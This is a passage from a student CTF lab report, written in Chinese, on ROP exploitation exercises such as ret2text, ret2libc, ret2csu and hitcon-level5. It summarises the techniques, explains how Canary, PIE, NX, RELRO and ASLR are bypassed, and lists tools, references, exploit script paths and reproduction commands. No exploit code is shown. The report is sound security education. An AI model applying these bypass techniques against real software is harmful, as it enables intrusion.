| ret2libc1 | 利用 system@plt 和已有 /bin/sh |
| ret2libc2 | 用 gets 写入 /bin/sh，再调用 system |
| ret2libc3 | 泄露 libc 地址，计算 system 和 /bin/sh |
| ret2csu | 在 64 位下用 `__libc_csu_init` 控制 rdi/rsi/rdx |

从 ret2text 到 ret2libc3，可以看到利用技术的递进关系：

```text
已有完整代码 -> 已有 libc 函数 -> 需要自己写参数 -> 需要自己查 libc
```

### 12.2 安全保护机制的作用

- **Canary**：如果开启，直接覆盖返回地址会导致程序检查失败，需要先泄露 cookie；
- **PIE**：如果开启，代码段地址会随机化，不能直接写死程序内地址，需要泄露基址；
- **NX**：阻止执行栈上的 shellcode，但无法阻止 ROP；只有将数据段也设为不可执行才有效；
- **RELRO**：Full RELRO 会让 GOT 只读，增加 GOT 劫持的难度；
- **ASLR**：让 libc 基址随机化，需要通过信息泄露计算基址。

### 12.3 工程实践中的启示

1. 避免使用 `gets`、`strncpy` 等不安全的字符串函数；
2. 编译时应开启 Canary、PIE、Full RELRO、NX 等保护；
3. 不要把可写数据段设为可执行，避免出现 RWX 段；
4. 对于需要运行旧程序的场景，应注意 libc 版本匹配问题。

### 12.4 工具使用体会

- `pwntools` 的 `ELF`、`p32/p64`、`flat`、`process`、`sendlineafter` 等接口极大简化了 exploit 编写；
- `gdb + pwndbg` 是分析栈帧和寄存器的核心工具；
- `ROPgadget` 可以快速找到所需的 gadget；
- 使用符号断点（如 `b 'gets@plt'`）比硬编码指令地址更通用；
- 使用 `ELF.plt`、`ELF.got`、`ELF.symbols`、`ELF.search` 可以避免在脚本中写大量魔法数字。

---

## 13. 参考资料

1. CTF-wiki：基本 ROP  
   <https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/>
2. CTF-wiki：中级 ROP  
   <https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/>
3. CTF-wiki：高级 ROP  
   <https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/advanced-rop/>
4. CTF-wiki 题目仓库  
   <https://github.com/ctf-wiki/ctf-challenges>
5. pwntools 官方文档  
   <https://docs.pwntools.com/>
6. System V AMD64 ABI  
   <https://refspecs.linuxfoundation.org/elf/x86-64-abi-0.99.pdf>
7. 课程讲义：《实验 2 讲解 2026》

---

## 附录 A：实验代码清单

基础题和中级题的 exploit 代码均放在对应题目目录下的 `exp.py` 中：

```text
EX2A/challenges/basic/ret2text/exp.py
EX2A/challenges/basic/ret2shellcode/exp.py
EX2A/challenges/basic/ret2syscall/exp.py
EX2A/challenges/basic/ret2libc1/exp.py
EX2A/challenges/basic/ret2libc2/exp.py
EX2A/challenges/basic/ret2libc3/exp.py
EX2A/challenges/medium/hitcon-level5/exp.py
```

参考脚本 `ref_exploit.py` 来自 CTF-wiki 官方仓库，仅用于对照，不作为本实验的最终 exploit。

## 附录 B：复现命令

```bash
cd /home/zc/2026-SSS
source EX2A/tools/env.sh

cd EX2A/challenges/basic/ret2text
python exp.py
```

其余题目同理。中级题 hitcon-level5 使用与题目配套的 64 位 glibc 2.23：

```bash
cd /home/zc/2026-SSS/EX2A/challenges/medium/hitcon-level5
python exp.py
```

## 附录 C：Git 仓库

Git 仓库地址：________________________________

仓库中按题目分别提交，包含环境配置、基础题 exploit 和中级题 exploit。提交记录可查看每一道题的完成过程。
